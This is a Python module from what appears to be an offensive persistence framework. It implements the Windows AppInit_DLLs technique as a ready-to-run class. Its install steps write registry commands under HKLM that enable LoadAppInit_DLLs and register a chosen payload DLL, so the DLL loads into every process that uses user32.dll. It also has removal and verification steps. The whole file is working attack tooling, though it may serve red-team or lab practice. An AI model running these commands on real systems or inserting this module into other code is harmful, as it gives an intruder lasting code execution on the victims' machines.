"""Windows AppInit_DLLs persistence."""

from __future__ import annotations

from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines, payload_param
from ...core.models import ShellStep, Step

WINDOWS_KEY = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows"


class AppInitTechnique(SairentoTechnique):
    id = "win-appinit"
    name = "AppInit_DLLs (HKLM)"
    platform = "windows"
    privilege = "admin"
    difficulty = 3
    summary = (
        "Sets LoadAppInit_DLLs=1 and AppInit_DLLs to a payload DLL, loading it into "
        "processes that load user32.dll (modern Windows may require a signed DLL)."
    )
    params = [name_param(), payload_param(r"C:\Tools\payload.dll")]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        return no_quotes_newlines(params, ["payload"])

    def install_steps(self, ctx, params) -> List[Step]:
        payload = params["payload"]
        return [
            ShellStep(
                f'reg add "{WINDOWS_KEY}" /v "LoadAppInit_DLLs" /t REG_DWORD /d 1 /f',
                "Enable LoadAppInit_DLLs",
            ),
            ShellStep(
                f'reg add "{WINDOWS_KEY}" /v "AppInit_DLLs" /t REG_SZ /d "{payload}" /f',
                "Set AppInit_DLLs payload",
            ),
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        return [
            ShellStep(
                f'reg add "{WINDOWS_KEY}" /v "LoadAppInit_DLLs" /t REG_DWORD /d 0 /f',
                "Disable LoadAppInit_DLLs",
            ),
            ShellStep(
                f'reg delete "{WINDOWS_KEY}" /v "AppInit_DLLs" /f >nul 2>&1',
                "Delete AppInit_DLLs value",
                ignore_error=True,
            ),
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        return [
            ShellStep(
                f'reg query "{WINDOWS_KEY}" /v "LoadAppInit_DLLs" >nul 2>&1',
                "Query LoadAppInit_DLLs",
            ),
            ShellStep(
                f'reg query "{WINDOWS_KEY}" /v "AppInit_DLLs" >nul 2>&1',
                "Query AppInit_DLLs",
            ),
        ]
